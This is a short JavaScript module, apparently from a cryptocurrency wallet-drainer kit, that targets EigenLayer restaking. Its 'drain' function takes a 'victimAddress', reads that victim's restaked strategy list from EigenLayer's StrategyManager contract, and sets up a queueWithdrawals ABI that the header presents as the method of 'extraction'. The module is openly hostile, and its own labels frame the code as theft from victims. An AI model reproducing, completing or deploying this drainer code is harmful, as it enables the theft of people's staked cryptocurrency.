/**
 * PROTOCOL: EigenLayer — Restaked ETH/LST extraction
 * CONFIRMED — Chain: ETH only.
 * Method: queueWithdrawals() on restaked positions
 */
const _eigenLayerDrain = (function() {
  const STRATEGY_MANAGER = "0x858646372CC42E1A627fcE94aa7A7033e7CF075A";
  const DELEGATION_MANAGER = "0x39053D51B77DC0d36036Fc1fCc8Cb819df8Ef37A";

  const SM_ABI = [
    "function stakerStrategyListLength(address) view returns (uint256)",
    "function stakerStrategyList(address, uint256) view returns (address)"
  ];

  const DM_ABI = [
    "function queueWithdrawals(tuple(address[] strategies, uint256[] shares, address withdrawer)[] queuedWithdrawalParams) returns (bytes32[])"
  ];

  async function drain(provider, victimAddress, chainId) {
    if (chainId !== 1) return null;

    const sm = new ethers.Contract(STRATEGY_MANAGER, SM_ABI, provider);
    const count = await sm.stakerStrategyListLength(victimAddress);
    if (count === 0n) return null;

    const strategies = [];
    for (let i = 0; i < Number(count); i++) {
      const strategy = await sm.stakerStrategyList(victimAddress, i);
      strategies.push(strategy);
    }

    return { strategies, victimAddress };
  }

  return { drain, STRATEGY_MANAGER, DELEGATION_MANAGER };
})();
